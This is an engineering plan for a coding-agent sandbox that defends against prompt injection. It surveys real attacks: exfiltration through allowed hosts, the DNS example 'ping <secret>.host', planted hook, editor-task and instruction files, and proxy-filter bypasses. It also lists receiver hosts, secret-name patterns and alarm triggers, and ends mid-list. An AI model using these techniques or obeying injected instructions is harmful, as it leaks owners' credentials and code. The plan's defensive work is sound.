# Plan: what the sandbox does about prompt injection

Status: phase 1 (U1 to U5) is built in the change that carries this copy; the rest is not.
Written against `main` at `ce0cf2f`; file and line references are as of that commit. The owner's
decisions so far are recorded in section 8.

## 1. The question, and the answer in short

Prompt injection is text the agent reads — a file in the repository, a web page, a dependency, a
tool's output — that makes it act for whoever wrote the text. `asbx` sits outside the agent. It
does not see the model's context and cannot stop the model from being fooled, and the research
below says that nothing placed in front of the model can be relied on to stop it either.

So the aim is not "the agent is never fooled". The aim is that **a fooled agent can do little, and
what it tries is seen**:

1. **Nothing of value leaves.** What the run can read cannot reach someone else.
2. **Nothing it writes runs later with more power.** A file written inside the sandbox is not
   executed or obeyed afterwards by a program outside it without the owner seeing that it changed.
3. **Every attempt is logged, and the telling ones raise an alarm.**
4. **The owner is not led into weakening 1–3 by accident**: the defaults, lint, and the documented
   workflow do not hand out the combination that makes injection pay.

`asbx` already does much of 1 and 2. The measured state (section 3) shows five places where it
does not. The plan closes those first with small, exact changes (phase 1), then makes an injected
run visible and stoppable (phase 2), then narrows the hosts a run may talk to, which is the hard
and valuable part (phase 3). Content scanning for injections is deliberately not part of it
(section 7).

## 2. What the research says

Two research agents read public sources on 2027-01-01: one on attacks against coding agents, one
on defences. Section 10 lists the sources and says which were read in full. I did not re-read
them; an implementer who relies on a specific figure should check it.

### 2.1 How injected coding agents have actually been used

| What happened | Examples (sources) | What decides it at a sandbox |
|---|---|---|
| Data left through a host that was allowed | The code host with the agent's own token: comments, commits, new public repositories [A10][A19][A24]. A model provider's upload API used with the attacker's key while the host was on the allowlist [A20e]. Download counters of a model hub, one character per repository [A5]. A request-catcher site on a default allowlist [A34] | A host allowlist does not stop it. Needed: no receiver hosts on the list, no credential in the run, rules per request on the hosts that must stay |
| A file written inside was run or obeyed later outside | The agent's own settings and hooks [A4][A20h]; editor tasks run on folder open [A13]; instruction files written in one pass and loaded in the next [A11]; git hooks, git configuration, a directory that looks like a repository [A15][A13][A2]; shell startup files [A2][A24] | File rules. A July 2026 survey found no sandbox broken directly: every escape went through such a file or through a helper outside the sandbox [A13] |
| Worms planting these files | Three in 2026 spread through hook configuration, editor tasks, rules files and instruction files [A25][A26][A28] | The same file rules; a list of what changed at the end of a run |
| DNS and other paths around the proxy | `ping <secret>.host` [A20g]; DNS resolved before the egress filter, fixed and later regressed at one vendor [D46]; an escape sequence that made the terminal look up a name [A20b] | The run must not resolve names itself; the terminal is outside the sandbox |
| Bugs in the filtering proxy | A host name with a zero byte passed a suffix check and another host was dialled; an empty allowlist meant "allow all" [A9]; a prefix check on trusted domains [A7] | Exact comparison of parsed names, and tests made from the published cases |
| A profile that allows by default | `(allow default)`, a mount, and LaunchServices started a shell outside [A13] | Deny by default; no LaunchServices; no mounts |
| Repository configuration acting before any prompt | MCP servers started and the API base URL redirected by project files [A23] | Harmless if the whole agent is inside and the redirected host is not allowed |

Success rates, as reported: vendors measure about 1% per attempt for the newest closed models in
coding scenarios [A37]; independent tests measure far more — 66.5% of malicious issues passing
every guardrail in one benchmark [A36d], and a rise from 29.2% to 95.6% when the agent's own
auto-approve is switched on [A36a]. The harness settings matter more than the model, and repeated
attempts matter more than single ones.

### 2.2 Which defences hold

- **Detection is not a boundary.** Classifiers, filters and marking of untrusted text fell to
  adaptive attacks at rates above 90% in the largest study, and human red-teamers broke every
  defence tried [D6]; later work says the same of visual and encoded injections [D7][D8]. The
  vendors that run such detectors run them beside fixed rules, not instead of them [D35][D19].
- **The rule that holds is structural.** An agent must not have all three of: untrusted input,
  access to something valuable, and a way to send it out [D1][D2]. For a coding agent the first is
  always present (the repository and its dependencies), so the sandbox must break one of the other
  two.
- **What shipping sandboxes do** [D17][D18][D24][D25][D32][D34]: deny-by-default egress through a
  proxy; name resolution only after the allow decision; write protection of `.git`, agent
  configuration, editor folders and shell files; credentials kept out of the sandbox and added by
  the proxy for one host only; rules per method and path on the hosts that must stay open; logs.
- **People approve what they are asked.** 97% of permission prompts are approved, and people
  caught 13.6% of planted dangerous commands in one study [D20]. A prompt per request is not a
  control.
- **Little evidence either way** for decoy credentials [D47] and none for upload limits. Both are
  cheap signals, not controls.

## 3. Where asbx stands today (measured)

A review agent built `ce0cf2f` and probed it. "Measured" below means a live probe, the compiled
profile, or `asbx policy explain`.

**Already closed**

- The built-in default reaches no host; no preset opens the web (compiled profile).
- Model keys and code-host tokens are removed from the run's environment even when a policy lists
  them (`cmd/asbx/session.go:123-167`; probe).
- The run cannot resolve names: the system resolver, `host`, `dig`, a raw packet to a public
  resolver, and `ping` were all refused (probe). DNS is not a way out.
- Keychain, pasteboard, LaunchServices, AppleEvents and job creation are refused in enforce mode
  (`internal/conformance/run_test.go:122-140, 1036-1057`).
- `.git/hooks/*`, `.git/config`, the directory `core.hooksPath` names, and the agent
  configuration in the workspace (`.claude/**`, `.mcp.json`, `.cursor/**`, `.codex/**`,
  `.gemini/**`, `.opencode/**`, `opencode.json*`, `.vscode/mcp.json`) are not writable (probe;
  `presets/default.yaml:15-23`, `cmd/asbx/guard.go:37-49`).
- The home is a throwaway, so shell startup files and agent state do not survive a run.
- The proxy decides on the parsed `host:port` and dials the address it vetted
  (`internal/netproxy/proxy.go:296-324`).

**Open, most serious first** (as measured at `ce0cf2f`; the last column says what phase 1 changed)

| # | Gap | Evidence | After phase 1 |
|---|---|---|---|
| G1 | **Observe mode is wide open**: every public host, the whole environment except provider keys, guarded credential files readable, `(allow default)` for system services other than the keychain. It is step 1 of the documented workflow | Probe: `https://example.com` fetched; `NPM_TOKEN`, `HF_TOKEN`, `SSH_AUTH_SOCK` and terminal session variables arrived; a fake `~/.config/gh/hosts.yml` was read. `cmd/asbx/observe.go:35`, `internal/backend/seatbelt/compile.go:377-430` | Narrowed by U2: guarded places are refused to reads, secret-looking variables are withheld, the pasteboard, trust services and mounts are refused, and observe says at the start that it is not a boundary. Public hosts stay open (D2) |
| G2 | **Files that other programs run or obey later are writable and unlogged** at the default level: `.vscode/tasks.json`, `.vscode/settings.json`, `.idea/*`, `.envrc`, `.husky/*` (also with `core.hooksPath` set), `.pre-commit-config.yaml`, `.devcontainer/*`, `.github/workflows/*`, `Makefile`, `package.json`, `.npmrc`, `.yarnrc.yml`, `.cargo/config.toml`, and the instruction files `CLAUDE.md`, `AGENTS.md`, `GEMINI.md`, `.cursorrules`, `.github/copilot-instructions.md` | Probe: each was written, and left 0 log entries at `--log denied` | Closed in the workspace by U1: editor, direnv, hook-manager and dev-container files are refused (`guard_write`); build files, CI workflows and instruction files stay writable and are logged as `watched` at every level (D1) |
| G3 | **Real-home policies with an agent preset** — what `policy generate` writes — let the run plant files that later sessions load or run (`~/.claude/rules/*.md`, memory files, output styles, a status-line script) and read the login and every past transcript | `asbx policy explain`; `internal/policy/load.go:196` | Narrowed by U3: the agent presets refuse what later sessions load or run and watch memory files and output styles; lint warns `real-home-agent` and `policy generate` writes the warning. The login and transcripts stay readable in a real home (D7) |
| G4 | **Lint does not know receiver hosts.** It flags `*`, `*.github.io`, `*.ngrok.io`; it passes `github.com`, `gist.github.com`, `pastebin.com`, `webhook.site` without a word | Lint of a scratch policy | Closed by U4: lint's `receiver` and `exposure` checks, and the owner section of `policy describe` |
| G5 | **The proxy sees a host name and nothing else on https.** It does not check that the TLS handshake names the host it allowed, keeps no totals per host, and cannot tell the owner's key from someone else's on a model host | `internal/netproxy/proxy.go:296-324, 362-393` | Narrowed by U5: on port 443 of a host name the handshake must name that host. Totals per host and the owner's key are later units |

Two accepted limits stay as they are and are named in the documents: the run may do anything
inside the workspace, including writing code that is wrong on purpose; and data can leave through
a host the policy allows. This plan narrows the second; it does not remove it.

## 4. Design rules for this work

- **Fixed rules, not guesses.** Everything that decides is a rule over names, paths, methods and
  hosts. Anything that judges content is a signal in the log at most.
- **`Decide` stays pure.** New policy keys go through `policy.Decide` and the conformance table.
  Run state (an alarm has fired, the network is cut) is kept apart from policy and is logged as
  such.
- **asbx never acts on the run's files for the run.** Reports about files come from kernel
  events, not from opening workspace files after the run, so a planted link cannot steer `asbx`.
  The one place that reads workspace files (the scan in U7) opens regular files only, without
  following links, with a size limit.
- **Refusals must be cheap to lift for one run.** Each new default denial can be opened by an
  overlay naming the file, as `.claude/**` can today. A default that people switch off wholesale
  protects nobody.
- **No paid model calls.** Every test uses the scripted endpoint, a local server, or a free model.
  The refusal of paid model hosts in this build is not touched.
- **Never weaken a conformance case.** Changes to the default profile are deliberate, and the
  evaluation baseline is re-recorded with the difference reviewed.

## 5. The work

Ten units in three phases, and two more that wait for a decision. Each unit is one reviewable
change with its tests; phase 1 can be one pull request.

### Phase 1 — close what is open today

#### U1. Files that run later: protect some, watch the rest (G2)

The split is by who triggers the file:

- **Protect** (not writable by default): files that take effect without the owner running a
  command of the project — opening the folder in an editor, entering the directory, making a
  commit through an installed hook manager, opening a dev container. `**/.vscode/**`,
  `**/.idea/**`, `**/*.code-workspace`, `**/.envrc`, `**/.husky/**`,
  `**/.pre-commit-config.yaml`, `**/.devcontainer/**`, `.devcontainer.json`.
- **Watch** (writable; every write logged at every log level and listed when the run ends):
  files that take effect when the owner runs the project's own commands or pushes, and files an
  agent reads as instructions. Build and package files (`Makefile`, `package.json`, `.npmrc`,
  `.yarnrc.yml`, `.cargo/config.toml`, `.bazelrc`, `.tool-versions`, `.mise.toml`,
  `.gitmodules`, `.gitattributes`), CI (`.github/workflows/**`, `.gitlab-ci.yml`), and
  instruction files (`CLAUDE.md`, `AGENTS.md`, `GEMINI.md`, `.cursorrules`,
  `.github/copilot-instructions.md`) at any depth. Also the creation of a file named `HEAD`
  outside `.git`, which is how a repository inside the workspace begins (the bare-repository gap).

Changes:

- `presets/default.yaml`: the protect list goes into `deny_write`.
- A new key `filesystem.watch_write` (patterns). The compiler gives the allow rule for these
  paths a report at every level; `Decide` answers allow as before and marks the event watched.
  The access log entry carries `watched: true`.
- When the run ends, one more line after the access-log line, built from those events only:
  `asbx: the run changed 3 files that other programs act on later: AGENTS.md, Makefile,
  .github/workflows/ci.yml`. `asbx log --watched DIR` lists them with the operation and the
  program.
- `docs/policy-reference.md`: the two rows of the known-gaps table that this answers.

Tests: a conformance row for each protected name (denied) and a sample of watched names (allowed,
logged at `--log denied`); the Husky case with `core.hooksPath` set; an overlay lifts one
protected file and nothing else; the end-of-run line with names that hold control characters;
mutation checks on the patterns.

To verify first: that a report on these allow rules costs nothing measurable, with
`eval/access-log-cost.sh` on a quiet machine; that the patterns match at depth zero as well as
deeper.

#### U2. Observe mode (G1)

Observe exists to record what a command needs, so it must let the command work. It does not have
to hand over credentials while doing so.

- Apply the guarded list in observe. A refused read of a guarded place is recorded as wanted, so
  `policy generate` can propose it for review, as it proposes other needs.
- Pass only the base variables plus those the owner names. Variables whose names look like
  secrets (`*TOKEN*`, `*SECRET*`, `*PASSWORD*`, `*_KEY`, `*CREDENTIAL*`, `DATABASE_URL`, `*_DSN`,
  `SSH_AUTH_SOCK`, and the terminal control variables the guard already knows) are withheld, and
  their names are printed once so the owner can pass one on purpose.
- Deny the pasteboard and the trust services in observe, and mounts.
- The network stays open to public hosts, because that is what is being recorded. Observe prints
  one line at the start saying that it is not a boundary, and connections to receiver hosts (U4)
  are marked in its log.
- The documents stop recommending observe as the first step for a real agent on content the owner
  did not write. The first step there is the built-in default and `asbx policy suggest`.

Tests: the probes that succeeded in the review now fail (token variables absent, guarded file
refused and recorded); `policy generate` from such a trace proposes the guarded read with a review
note; the existing observe goldens still hold apart from the intended differences.

#### U3. Agent state in the real home (G3)

- `presets/agent/claude.yaml` and `presets/agent/opencode.yaml`: under a real home, deny writes to
  what later sessions load as rules or run (`rules/**`, the status-line script, imports named by
  the instruction file), and watch memory files and output styles.
- Lint warning `real-home-agent`: a policy with `home.mode: real` and an agent preset exposes the
  agent's login and every past transcript to the run, and says so with the paths.
- `policy generate` writes a comment with the same warning at the top of what it generates.

To verify first: the exact files each supported agent version loads or runs from its state
directory, from the vendors' documents. The list changes between versions; the preset says which
version it was checked against.

#### U4. Lint knows where data can be received (G4)

- A table in `internal/lint` of hosts where anyone with an account can receive what is sent, by
  kind: code hosts and their APIs, gists and paste sites, request catchers, file sharing, object
  storage, chat webhooks, tunnels, package registries that take uploads, model hubs, model
  providers. Exact hosts give a warning that names the kind; wildcards over hosting domains that
  serve anyone (`*.amazonaws.com`, `*.cloudfront.net`, `*.pages.dev`, `*.workers.dev`,
  `*.vercel.app`, `*.web.app`, `*.herokuapp.com`, `*.trycloudflare.com` and the like) are errors,
  as `*.github.io` is today.
- A combined check `exposure`. For a coding agent untrusted input is always present, so the check
  is: does this policy let the run read something valuable (a real home, a guarded place opened by
  a rule, a secret-looking name in `env.pass`) **and** reach a receiver host? If so, lint says
  which value and which host, in one sentence.
- `asbx policy describe` gains a section with the same three lists: what of value is readable,
  where data can go, which run-later files are writable.

Tests: table-driven; the scratch policy of the review now warns on every host it named; no
warning on the built-in default or the shipped presets beyond what is intended (the Go proxy and
the npm registry are receivers in a weak sense and are reported as such, once).

#### U5. The proxy checks the handshake, and is tested against published bypasses (G5, first part)

- For CONNECT to port 443 with a host name: read the TLS ClientHello before connecting bytes
  onward, and require its server name to equal the allowed host (case and a trailing dot aside).
  A different name, no name, or bytes that are not TLS are refused and logged with the reason and
  the name seen. This closes the use of an allowed host's address to reach another site served
  from the same address. A policy can list a host that must carry something other than TLS on 443.
- A test table from the published proxy bugs: a zero byte in the host, a suffix or prefix match,
  a trailing dot, mixed case, encoded dots, numeric and octal addresses, IPv6 forms, user
  information, an empty allowlist. Each must be refused or compared exactly.

Limit, stated in the documents: a request whose encrypted `Host` header differs from the
handshake name is still not seen.

To verify first: that curl, Go, Node, Python and git send a server name equal to the CONNECT host
through the proxy, including with large handshakes that span more than one record.

### Phase 2 — see an injected run, and stop it

#### U6. Alarms

Some refused attempts almost never occur in an honest run. They are already in the access log;
today nothing says they matter.

| Alarm | Trigger | Grade |
|---|---|---|
| `credential-probe` | A refused read of a credential place on the sensitive list: ssh keys, cloud credentials, keychains, browser stores, tokens of code hosts and registries | alarm |
| `control-probe` | A refused start of, or service request by, `security`, `osascript`, `launchctl`, `screencapture`; and of `open`, `pbcopy`, `pbpaste` | alarm; notice for the last three |
| `receiver-host` | A refused connection to a host on the receiver table | alarm |
| `handshake-mismatch` | U5 refused a handshake | alarm |
| `trap-write` | A refused write to a protected run-later file or to agent configuration | notice |
| `placeholder-leak` | With U8: a placeholder credential seen going anywhere but its own host | alarm |

- **Decoy files.** The kernel reports no denial for a name that does not exist, so a search for
  `~/.ssh/id_ed25519` in a throwaway home leaves no trace today. `fillHome` (`cmd/asbx/run.go`)
  creates empty files at the classic credential paths of the throwaway home. They are on the
  sensitive list, so nothing is readable; the point is that the attempt is now reported.
- **Clear refusals.** The default policy denies starting the programs of `control-probe`, so the
  log has one exact line instead of a failed service request.
- **In the log.** Entries carry `alarm: NAME`; the footer counts them; `asbx log --alarms DIR`
  lists them; the last line of the run names them.
- **Action.** `--on-alarm log|cut-network|stop`, default `log`. `cut-network` closes the proxy and
  keeps it closed, so nothing more leaves while the agent stays up to be looked at; `stop` ends
  the command. The state lives beside the proxy (`accessLog.kernel` and `accessLog.proxy` in
  `cmd/asbx/accesslog.go` see every event as it comes), not in `Decide`.

Honest limits: a kernel report arrives some time after the attempt (the footer's
`kernel_delay_ms`), so an action limits what follows an alarm and cannot undo what came before —
though the triggering attempt was itself refused. A process that detached itself is not stopped.
Evidence that decoys catch real attacks is thin [D47]; this is a cheap signal.

To verify first, before any grade is final: run the existing evaluation tasks and count alarms in
honest runs. An `alarm` grade must be silent there. `FINDINGS.md` records a real model that, once
refused, tried a link and `sudo`; those must be notices, not alarms, or the feature will be
switched off.

#### U7. Know what the workspace tells the agent before it starts

- `asbx scan [--workspace DIR]` lists the files an agent will load or run from the workspace:
  instruction files, agent settings with hooks, MCP configuration, rules and skills.
- In instruction files it reports characters a person does not see and a model reads: the Unicode
  tag block, direction controls, zero-width characters, variation selectors used in runs, and
  HTML comments in Markdown, with counts and positions. It warns; it does not change files.
  Encodings and look-alike letters pass it [D48], and the documents say so.
- `asbx run` prints one line when the scan finds hidden characters or configuration that starts
  programs (`--scan=off` silences it).
- A preset `hardening/untrusted-workspace` denies reading those files, for running an agent on a
  repository without loading that repository's instructions, hooks and servers.

Tests: fixtures for each character class; links, huge files and special files are skipped and
counted; output is quoted so that nothing from a scanned file reaches the terminal raw.

To verify first: that each supported agent starts cleanly when its instruction files are
unreadable.

### Phase 3 — narrow what an allowed host can be used for

#### U8. Brokers: the proxy holds the credential and allows only the requests that are needed

This settles the open decision on the model credential, in the way the earlier plan recommended.

A broker is a named local plain-http address that stands for one upstream https host. The run is
pointed at it through the client's own base-URL setting. Because the hop is plain http, the proxy
sees each request whole, with no certificate authority and no interception.

```yaml
network:
  brokers:
    - name: anthropic
      upstream: https://api.anthropic.com
      env: ANTHROPIC_BASE_URL            # the run gets the local address in this variable
      credential: {from_env: ANTHROPIC_API_KEY, header: x-api-key}
      allow:
        - {method: POST, path: /v1/messages}
        - {method: POST, path: /v1/messages/count_tokens}
      server_tools: []                   # provider-side tools a request may declare
```

- The run holds a placeholder, never the key. The proxy removes any credential the run sends,
  adds the owner's, and connects to the upstream with TLS. So the key cannot be stolen, and **a
  key from somewhere else cannot be used on that host** — the upload of data to an attacker's
  account at an allowed provider [A20e].
- Only listed methods and paths pass; an upload endpoint is simply not listed.
- A brokered host is reachable only through its broker: a direct CONNECT to it is refused.
- The broker serves the run only: it listens on loopback, and a request must carry the run's
  placeholder, which is random per run, or it is refused. Otherwise any local program could spend
  the owner's key through it.
- `server_tools`: a model request can ask the provider to fetch a URL on the provider's side.
  That request never passes our proxy again, so it is a way out that no host rule sees. The broker
  reads the tool declarations of a request and refuses those not listed.
- Requests are logged as plain-http entries are today: method, path, status, bytes, the query
  dropped. Bodies are never logged.
- The key comes from `asbx`'s own environment or a file the run cannot read, never from the
  policy. The base-URL variable is set by `asbx`, and the agent settings that could override it
  are already unwritable.
- Agent presets carry the broker for their provider. The paid-host refusal of this build still
  applies to a broker's upstream.

Not covered: logins by OAuth with refresh tokens; those stay as they are and the documents say so.

Tests against a local TLS upstream with a test authority, never a real provider: the key is added
and the run's own is dropped; a foreign key in any known header is dropped; an unlisted path or
method is refused and logged; streaming responses pass unbuffered; a declared provider-side tool
not on the list is refused; redirects are not followed; a direct CONNECT to the upstream is
refused; the placeholder seen at any other host raises `placeholder-leak`.

To verify first: the paths each supported agent really calls and the provider-side tools it
declares, recorded against the scripted endpoint.

#### U9. A broker for git

The code host is the channel used most often in real incidents. With a broker, a policy can allow
fetching from a host and pushing only to named repositories.

- The throwaway `~/.gitconfig` that `asbx` already writes gains a rewrite of `https://HOST/` to
  the broker's address.
- Rules: `fetch: [patterns]`, `push: [patterns]` over `owner/repository`. The broker reads the
  three requests of git's http protocol, allows `upload-pack` for fetch patterns and
  `receive-pack` for push patterns, and adds the owner's token only there.
- The host's API is a separate broker with its own paths, or stays closed.
- Lint: a host that has a broker and is also allowed directly is an error.

Tests with a local git http server: clone and fetch of an allowed repository; push to a listed
one; push to any other refused and logged; the token never sent for a repository that is not
listed.

#### U10. Totals per host

- The proxy keeps bytes sent per host for the run, from the counts it already has per connection.
- `network.budget` sets a number for a host or for all; passing it raises a notice, and with
  `on_exceed: close` ends that host's connections. Default: no limit, notice at a generous
  number.
- `asbx log --hosts` shows the totals against the budgets.

A secret fits in a few bytes, so this catches the copying of a source tree, not the theft of a
key. No published evidence for or against it was found.

### Waiting for a decision

#### U11. What the run prints reaches the owner's terminal

A terminal acts on some of what is printed to it: it can write the clipboard, open links, fetch
or store files in some products, and in one fixed case looked up a host name [A20b]. The run's
output goes to the owner's terminal unfiltered, so this is a path around the pasteboard and
network rules. Closing it means `asbx` standing between the run and the terminal and dropping a
list of sequences, which is a real piece of work (window size, raw mode, job control) and can
break an agent's display. To verify first, from the terminals' documents and a scripted terminal
in tests, never on the owner's terminal: which sequences the common terminals act on by default.

#### U12. Looking inside TLS for chosen hosts

A certificate authority made for one run would allow rules per request on hosts whose clients
have no base-URL setting. It breaks clients that pin certificates, needs every trust setting of
every tool, and adds a parser to attack. Recommendation: not now; revisit only if brokers prove
too narrow.

## 6. What each attack meets after this

| Attack (2.1) | Today | After |
|---|---|---|
| Code host as the way out | Closed by default; open as soon as a policy allows the host | Lint names the host as a receiver (U4); fetch-only or named-repository push (U9) |
| Someone else's key on a model host | Not reachable in this build; open once a model host is allowed | Closed (U8) |
| Provider-side fetch asked for in a model request | Not seen | Refused unless listed (U8) |
| Counters and other small channels on an allowed host | Not seen | Rules per path where brokered; otherwise still open, stated |
| Request catchers, paste sites | Refused unless allowed; no alarm | Refused, and an alarm (U4, U6) |
| Another site on an allowed host's address | Possible | Refused (U5) |
| DNS | Closed | Closed |
| Editor tasks, direnv, hook managers, dev containers | Writable, unlogged | Refused by default (U1) |
| Instruction, build and CI files | Writable, unlogged | Logged and listed at the end (U1); readable copy can be hidden (U7) |
| Agent settings, hooks, MCP configuration, git hooks and config | Refused | Refused, and a notice (U6) |
| Agent state in a real home | Writable; login and transcripts readable | Rules and scripts refused; a warning (U3) |
| Looking for credentials | Refused; unlogged when the file does not exist | Refused, logged, an alarm, optionally the network cut (U6) |
| Hidden text in instruction files | Not seen | Reported before the run (U7) |
| A recording run with everything open | Open | Credentials withheld; still not a boundary, and says so (U2) |
| Wrong code written on purpose in the workspace | Accepted | Accepted: the owner's review of the change is the control |

## 7. What this plan leaves out, and why

- **A classifier or filter on content, as a verdict.** Broken by adaptive attacks at rates above
  90% [D6]; it would also need a paid or a weak local model, and would see only plain http.
- **Rewriting or marking what the agent reads.** The proxy cannot know what reaches the context,
  and rewriting breaks files.
- **A latch that tightens the run after it read something sensitive.** Allowed reads are reported
  late by the kernel, so the run could send before the latch closed. Separate runs with separate
  policies do the same job without the race, and lint (U4) checks each policy.
- **A prompt for every new host.** People approve nearly everything [D20]. The refusal, the log,
  and `asbx policy suggest` afterwards stay the way to widen a policy.
- **Trusting the agent's own classifier as the boundary.** Its maker calls it a convenience, not
  a boundary [D22].

## 8. Decisions for the owner

| # | Decision | Recommendation | Status |
|---|---|---|---|
| D1 | Instruction files (`CLAUDE.md`, `AGENTS.md`, …): refuse writes by default, or watch | Watch. Agents write them in normal work, and a refusal there invites a broad exception. Refuse editor, direnv, hook-manager and dev-container files | **Decided 2027-01-01: allow and report** |
| D2 | Observe: keep the network open | Yes, with the credentials withheld and the warning; it is a recorder | Recommendation taken 2027-01-02: the owner was told it would be and raised no objection |
| D3 | Default action on an alarm | `log`, until honest runs are shown to raise none; then consider `cut-network` | **Decided 2027-01-01: log only** |
| D4 | The model credential | The proxy adds it (U8). This replaces the open decision of the default-policy work | **Decided 2027-01-02: C for now** — the run may use the agent's stored login, so that Claude Code and Codex work with little setup. See 8.1 and 8.2. U8 stays as the later hardening; it is not built first |
| D5 | Provider-side tools under the built-in default | None listed; a policy names those it wants | Not needed until U8 is built |
| D6 | Scope | `PLAN.md` puts rules per URL and TLS interception out of scope. Brokers bring rules per request for plain-http hops into scope; interception stays out | Recommendation taken 2027-01-02, as D2: brokers and rules per request wait for U8; interception stays out |
| D7 | `policy generate` writes real-home policies | Keep for now with the warning (U3); moving it to a throwaway home is its own change | Recommendation taken 2027-01-02, as D2 |
| D8 | Which login Claude Code gets under C | A token made with `claude setup-token`, not the Keychain login | **Decided 2027-01-02: the setup token** |
| D9 | Which login Codex gets under C | A sign-in of its own for sandboxed runs, not the everyday `~/.codex` login | **Decided 2027-01-02: the separate sign-in** |
| D10 | How the refusal of paid model hosts is lifted for the owner's runs | A command-line flag only, never a policy key; evaluation never passes it | **Decided 2027-01-02: a command-line flag only** |

### 8.1 The model credential in more detail (D4)

The question is how an agent inside the sandbox gets what it needs to call its model provider.
Today it gets nothing: provider keys are removed from the run's environment, and this build
refuses paid model hosts whatever the policy says, so a real agent works only with a local or a
free model. The decision matters from the day that refusal is lifted.

| | A. The proxy adds the key (U8) | B. Pass the key to the run | C. Let the run read the stored login |
|---|---|---|---|
| How | The run gets a placeholder and a local address; `asbx` holds the key and adds it to each request | One environment variable is passed; the provider's host is allowed as a tunnel | The keychain service or the agent's credentials file is opened to the run |
| Can a fooled agent take the credential | No: it never has it | Yes: it can read it and send it to any allowed host, or write it into a file or a commit | Yes, and a login token is worth more than a key: it is long-lived and covers the whole account |
| Can someone else's key be used on the provider's host to carry data out | No: the run's own credentials are dropped | Yes | Yes |
| Can upload endpoints and provider-side fetching be refused | Yes, per path and per declared tool | No: the tunnel is opaque | No |
| Works with a key bought per use | Yes | Yes | Not needed |
| Works with a subscription login (a sign-in with refresh tokens) | Not in the first version: the proxy would have to hold and renew the login itself | No | Yes — the only one that does today |
| Work to build | The largest: a forwarding component with streaming, and a definition per provider that must follow the agent's versions | A policy switch and a lint warning | A preset rule and a lint warning |
| What can break | An agent version that calls a path not yet listed is refused, visibly, until the definition is updated | Nothing | Nothing |
| New risk it brings | `asbx` holds the key in memory and sees the requests in the clear on the local hop. The hop must accept only the run: it checks the run's placeholder and listens on loopback only | The key's whole value is exposed to every run | Everything the login or the keychain gives is exposed |

What decides it is which credential the owner means to use under `asbx`:

- **A key bought per use**: A is clearly the right end state. B is a possible stopgap if a first
  real run is wanted before A exists — with a key that has a spending limit, and a lint warning
  that says what it exposes.
- **A subscription login**: only C works without more building, and C is the weakest. The
  alternatives are to extend A to hold and renew the login (more work, and it follows one
  provider's sign-in flow), or to use a key for sandboxed runs and keep the subscription for
  unsandboxed ones.

Whatever is chosen, it cannot be tried against a paid provider under the project's no-paid-calls
rule; A would be built and tested against the scripted endpoint and a local TLS server.

Correction to the table after the lookups of 8.2: for Claude Code a subscription credential *can*
be passed in a variable (a token made with `claude setup-token`), so B's "no" in the subscription
row holds for Codex on personal plans, not for Claude Code.

### 8.2 What C takes (decided: C for now)

Two lookups on 2027-01-02 read the vendors' documents, and for Codex also its source at the
latest release; section 10 lists them. Statements marked "source" are from Codex's code, not its
documents; "not documented" means the documents are silent.

**Two things in asbx stand in the way of any form of C**

1. This build refuses paid model hosts in every mode (`internal/netproxy/paid.go`). A
   subscription login is useless without its provider's hosts. The refusal has to become
   something the owner can lift for a run, while the project's own tests and evaluation never do.
   Decided (D10): a command-line flag only (`asbx run --allow-paid-models`), not a policy key,
   so that no policy file can switch it on; the evaluation drivers never pass it, and a test
   holds that; the run's first line says that paid hosts are open. The choices not taken were a
   policy key, which any policy file could then set, and removing the refusal, which would drop
   the protection against spending by accident in tests and evaluation.
2. The Keychain is on the sensitive list, which no rule can open, and its service is refused. So
   "read the stored login" cannot mean opening the Keychain to the run, which would also expose
   every other item in it.

**Claude Code**

- On macOS the subscription login is in the Keychain; a file `~/.claude/.credentials.json` is
  used only when the Keychain refuses a write. Whether Claude Code reads that file when the
  Keychain cannot be reached is not documented. `CLAUDE_CONFIG_DIR` changes both the file's place
  and the Keychain entry that is looked up.
- The login renews itself, and a renewal replaces the token it was made with: the documents
  record that two sessions renewing with the same token "revoked the saved login". A copy handed
  to a run would therefore, sooner or later, sign the owner out of Claude Code outside the
  sandbox — unless `asbx` wrote the renewed login back into the Keychain, which means copying a
  file the run controlled into the owner's Keychain.
- There is a credential made for this case: `claude setup-token` creates a token for
  subscription plans that lasts one year, is stored nowhere, and is read from the variable
  `CLAUDE_CODE_OAUTH_TOKEN`, which takes precedence over the Keychain. It cannot start Remote
  Control sessions or fetch claude.ai connectors. Its exact scope is not documented, and it is
  not renewed.

  **Form for asbx (decided, D8):** the owner makes the token once and keeps it where `asbx`
  reads it outside the run. A new policy key names credential variables that pass to the run on purpose (today
  provider variables are removed even when `env.pass` lists them). The `agent/claude` preset
  allows `api.anthropic.com`, and sets the documented switches that turn off updates, telemetry
  and error reporting. This works with the throwaway home and touches neither the Keychain nor
  the owner's saved login.

  To verify: that a run with this token needs no host but `api.anthropic.com` (the sign-in and
  renewal hosts `claude.ai` and `platform.claude.com` should not be needed), and how such a token
  is revoked.

**Codex**

- The login is a file by default, `~/.codex/auth.json` under `CODEX_HOME`, holding an access
  token, a refresh token and an identity token (default from the source; the documents do not
  state it). A keyring mode exists and is tied to the `CODEX_HOME` path.
- Codex renews the tokens during use and writes them back by putting a new file in place of the
  old one, so it needs to write the directory that holds the file. A renewed refresh token
  replaces the old one; the documents tell users not to share one file between concurrent jobs or
  machines.
- No long-lived token exists for personal plans. Access tokens for automation are for Business
  and Enterprise workspaces; an API key is billed per use.
- Hosts (source): `chatgpt.com` for model requests with a ChatGPT login and `auth.openai.com` for
  renewal; metrics, update checks and provider-side web search can be switched off in its
  configuration.
- Its own sandbox uses `sandbox-exec`, which cannot run inside `asbx` (measured in the review of
  the access log: a nested `sandbox-exec` fails). Codex must run with `--sandbox
  danger-full-access`; its documents recommend exactly this where an outer boundary exists.

  **Form for asbx (decided, D9):** a login of its own for sandboxed runs. The owner signs in
  once with
  `CODEX_HOME` set to a directory that `asbx` keeps for this (outside every workspace and outside
  `~/.codex`). A new `agent/codex` preset sets `CODEX_HOME` to it, lets the run write the login
  file and its replacement there, writes the configuration file itself at each start and refuses
  the run's writes to it, and allows the two hosts. The owner's everyday login in `~/.codex` is
  never shown to a run and cannot be signed out by one; the sandbox's login can be ended on its
  own.

  To verify: the name of the temporary file Codex writes before it replaces the login file, so
  that the rule can be that narrow; whether anything else in that directory is read as
  configuration at start.

**What C gives up, and what still limits it**

With C the run holds a credential and reaches its provider through a tunnel `asbx` cannot look
into. A fooled agent can send that credential out through the provider's own host, for example
into another account there, and nothing in `asbx` sees it. Guarantee 1 of this plan then holds
for everything except the agent's own login. What limits the damage:

- the credential is the narrowest that works: a token that cannot be renewed for Claude Code, a
  separate sign-in for Codex, never the Keychain and never the owner's everyday login;
